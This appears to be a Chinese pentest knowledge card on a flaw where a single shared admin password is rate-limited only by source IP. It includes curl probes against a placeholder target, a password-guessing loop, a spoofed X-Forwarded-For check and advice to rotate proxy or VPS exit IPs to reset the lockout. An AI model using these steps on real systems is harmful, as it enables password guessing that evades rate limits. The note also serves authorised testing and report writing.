# 单口令闸门 + 仅按源 IP 计数的锁定 = 可无限尝试的在线口令验证面

## 适用条件
- Web 后台登录/管理口令接口以**单一共享口令**为唯一闸门（无用户名维度）。
- 失败计数按 **TCP 源 IP** 而非账号/全局，且无跨 IP 聚合熔断。
- 无验证码、无二次认证、无账号锁定（单口令系统天然没有账号锁）。
- 攻击侧持有 ≥2 个可切换出口（云主机 / 代理池）。

## 判据（三步定位）
```bash
H=https://TARGET
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 1) 基线：错口令 → 401（证明接口存在且是单口令闸门，不是 404）
curl -sS --noproxy '*' -A "$UA" -X POST "$H/api/admin" \
  -H 'Content-Type: application/json' -d '{"action":"get_data","password":"probe1"}' -w ' [%{http_code}]\n'

# 2) 同出口连续失败 → 429 + Retry-After（注意：阈值不是固定 8，可能是窗口化/随机，实测过 8 次也过 9 次都不锁的情况）
for i in $(seq 1 12); do
  curl -sS --noproxy '*' -A "$UA" -X POST "$H/api/admin" \
    -H 'Content-Type: application/json' -d "{\"action\":\"get_data\",\"password\":\"p$i\"}" \
    -o /dev/null -D - -w "  #$i [%{http_code}]\n" | grep -iE 'retry-after|一次|\[4'
done

# 3) 转发头对照（排除 Header 绕过，证明取真实源 IP）
curl -sS --noproxy '*' -A "$UA" -X POST "$H/api/admin" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 45.77.11.22' \
  -d '{"action":"get_data","password":"p13"}' -w ' [%{http_code}]\n'
# 仍 429 → 限速器不采信转发头

# 4) 换出口后重放 → 立即 401（锁定按 IP 隔离）
#    平台代理池：proxy_pool_control rotate / pin；或换 VPS 出口
```

判据成立的四条同时满足：401/429 二值可分、转发头无效、换出口立刻回到 401、无验证码。

## 坑
1. **不要写死「8 次锁 10 分钟」**：同一实现不同时间实测既有 8 次即 429，也有连续 9/8 次不触发的情况（窗口化或阈值漂移）。结论按「存在按 IP 锁定且换出口即重置」表述。
2. **走 mitm 代理 vs 直连出口是两条独立计数**：验证「按 IP 隔离」时必须明确记录每一步的真实出口 IP，否则会被误判成「锁已过期」。
3. **单口令接口的 401/429 极快（0.5s 级）**，适合低噪声小规模定向尝试；但任务约束通常给 ≤50 次/入口，别越界。
4. **不要把「可无限尝试」写成「已进入后台」**：未命中口令就是未取得任何数据。

## 影响表述模板
「POST <path> 管理口令接口仅按 TCP 源 IP 计数，失败达阈值返回 429 + Retry-After: <n>，但无验证码、无账号锁定，且转发头伪造全部无效却可通过更换出口 IP 立即恢复 401 —— 把单一 IP 的锁定降级为可无限轮换的在线口令验证面。」

## 同类可迁移目标
任何「单口令 + 按 IP 限速」的自研后台：Next.js App Router 的 `/api/admin` action 分发、PHP 单入口 `admin.php?act=`、Java 单体 `/manage/login` 的一元口令升级版。